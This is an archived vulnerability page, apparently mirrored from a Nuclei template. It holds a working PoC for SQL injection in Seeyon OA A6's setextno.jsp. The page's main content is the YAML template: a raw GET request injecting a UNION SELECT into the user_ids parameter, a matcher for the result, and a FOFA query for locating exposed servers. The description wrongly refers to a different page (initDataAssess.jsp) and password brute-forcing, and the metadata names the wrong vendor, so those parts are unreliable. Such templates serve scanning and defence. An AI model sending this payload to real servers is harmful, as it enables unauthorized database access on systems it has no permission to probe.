---
title: 'seeyon-oa-setextno-sqli: Seeyon OA A6 setextno.jsp - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Seeyon OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/seeyon/seeyon-oa-setextno-sqli.yaml
biupoc_url: https://poc.biu.life/ti/RkRxxchAmsSBoiIbICdI6qmsh5hrv9zmkWnQrc1OEYDufUp3FXn3P36oSVua_m8lUC_HusWNAMdOvQ1tPdo307PkxcUSSf-nAjs8-tOumfE
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E8%87%B4%E8%BF%9COA-A6-setextno.jsp-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E8%87%B4%E8%BF%9Coa/%E8%87%B4%E8%BF%9COA%20A6%20setextno.jsp%20sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/
- https://www.hackjie.com/docs/3300.html
- https://cloud.tencent.com/developer/article/2437234
- https://leeyuxun.github.io/%E8%87%B4%E8%BF%9COA%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.html
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/Seeyon_OA_A6_setextno.jsp_SQL_injection.json
- https://www.getmonero.us/down/www.0-sec.org/0day/%E8%87%B4%E8%BF%9Coa/7.html
- https://disk.scan.cm/zlsec/zlsec_info/document/wiki/PeiQi_Wiki/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%20A6%20setextno.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md?hash=6b2qz0V8
---

# seeyon-oa-setextno-sqli: Seeyon OA A6 setextno.jsp - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/RkRxxchAmsSBoiIbICdI6qmsh5hrv9zmkWnQrc1OEYDufUp3FXn3P36oSVua_m8lUC_HusWNAMdOvQ1tPdo307PkxcUSSf-nAjs8-tOumfE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Seeyon OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Seeyon OA A6 initDataAssess.jsp has leaked user sensitive information,You can blast the user password through the obtained username to enter the background for further attacks

## PoC

```yaml
id: seeyon-oa-setextno-sqli

info:
  name: Seeyon OA A6 setextno.jsp - SQL Injection
  author: SleepingBag945
  severity: high
  description: |
    Seeyon OA A6 initDataAssess.jsp has leaked user sensitive information,You can blast the user password through the obtained username to enter the background for further attacks
  reference:
    - https://github.com/achuna33/MYExploit/blob/8ffbf7ee60cbd77ad90b0831b93846aba224ab29/src/main/java/com/achuna33/Controllers/SeeyonController.java
    - http://wiki.peiqi.tech/wiki/oa/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%20A6%20setextno.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
    - https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E8%87%B4%E8%BF%9COA%20A6%20setextno.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    fofa-query: body="yyoa" && app="致远互联-OA"
  tags: seeyon,oa,sqli,vuln
variables:
  num: "999999999"

http:
  - raw:
      - |
        GET /yyoa/ext/trafaxserver/ExtnoManage/setextno.jsp?user_ids=(99999)+union+all+select+1,2,(md5({{num}})),4# HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '{{md5({{num}})}}'

      - type: status
        status:
          - 200
# digest: 4a0a004730450220604f73af7b854c2c97f536d44e15a65c5fb5293cca9d58759927246b90f86995022100aca8ceadd2bb823dfe8fa7b01b94b00b8e7bc1b7713c227504d6d0d0cbf440f1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_seeyon-oa-setextno-sqli-seeyon-oa-a6-setextno-jsp-sql-injection.yaml`](../../pocs/2025/2025_seeyon-oa-setextno-sqli-seeyon-oa-a6-setextno-jsp-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/seeyon/seeyon-oa-setextno-sqli.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E8%87%B4%E8%BF%9COA-A6-setextno.jsp-SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/%E8%87%B4%E8%BF%9Coa/%E8%87%B4%E8%BF%9COA%20A6%20setextno.jsp%20sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E/
- https://www.hackjie.com/docs/3300.html
- https://cloud.tencent.com/developer/article/2437234
- https://leeyuxun.github.io/%E8%87%B4%E8%BF%9COA%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.html
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/Seeyon_OA_A6_setextno.jsp_SQL_injection.json
- https://www.getmonero.us/down/www.0-sec.org/0day/%E8%87%B4%E8%BF%9Coa/7.html
- https://disk.scan.cm/zlsec/zlsec_info/document/wiki/PeiQi_Wiki/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E8%87%B4%E8%BF%9COA/%E8%87%B4%E8%BF%9COA%20A6%20setextno.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md?hash=6b2qz0V8
